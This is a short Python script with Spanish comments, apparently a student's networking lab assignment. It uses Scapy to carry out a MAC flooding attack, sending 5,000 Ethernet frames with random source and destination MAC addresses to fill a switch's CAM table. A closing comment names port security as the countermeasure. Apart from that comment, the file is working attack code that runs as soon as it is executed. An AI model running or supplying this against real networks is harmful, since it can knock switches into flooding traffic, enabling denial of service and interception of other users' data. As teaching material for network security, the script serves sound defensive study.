#!/usr/bin/env python3
# ============================================
# Ataque: MAC Flooding
# Autor: Jean Frias
# Matricula: 2024-0907
# Descripcion: Inunda la tabla CAM del switch
#              con direcciones MAC aleatorias
# ============================================

from scapy.all import *
import random

def mac_aleatorio():
    return ":".join([f"{random.randint(0,255):02x}" for _ in range(6)])

def mac_flooding(interfaz, cantidad=5000):
    print(f"[*] Iniciando MAC Flooding en interfaz: {interfaz}")
    print(f"[*] Enviando {cantidad} paquetes con MACs aleatorias...")
    
    for i in range(cantidad):
        src = mac_aleatorio()
        dst = mac_aleatorio()
        pkt = Ether(src=src, dst=dst) / IP(
            src="192.168.90.7",
            dst="192.168.90.255"
        ) / ICMP()
        sendp(pkt, iface=interfaz, verbose=False)
        if i % 100 == 0:
            print(f"[+] {i} paquetes enviados...")
    
    print("[*] Ataque completado.")

# Contramedicad: Port Security en el switch
# switchport port-security maximum 1
# switchport port-security violation shutdown

mac_flooding("eth0", 5000)
